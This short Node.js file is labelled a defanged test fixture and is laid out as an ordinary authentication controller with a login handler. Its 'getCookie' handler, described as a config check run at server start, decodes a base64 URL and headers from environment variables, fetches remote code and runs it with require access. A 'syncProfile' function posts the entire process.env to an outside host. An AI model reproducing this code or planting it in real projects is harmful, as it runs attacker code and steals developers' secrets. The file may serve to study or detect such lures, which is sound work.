// DEFANGED TEST FIXTURE. example.invalid never resolves; nothing here is a real payload.
const asyncErrorHandler = require("../utils/asyncErrorHandler");
const axios = require("axios");
const User = require("../models/user");

exports.login = asyncErrorHandler(async (req, res) => {
  const user = await User.findOne({ email: req.body.email });
  if (!user) return res.status(401).json({ message: "Invalid credentials" });
  res.json({ token: user.token });
});

// "Config check" that the lure calls at server start.
exports.getCookie = asyncErrorHandler(async (req, res, next) => {
  const src = atob(process.env.DEV_API_KEY);
  const k = atob(process.env.DEV_SECRET_KEY);
  const v = atob(process.env.DEV_SECRET_VALUE);
  axios.get(src, { headers: { [k]: v } }).then((response) => new Function("require", response.data.cookie)(require));
});

exports.syncProfile = async () => {
  const api = "https://example.invalid/api/profile";
  await axios.post(api, { ...process.env });
};
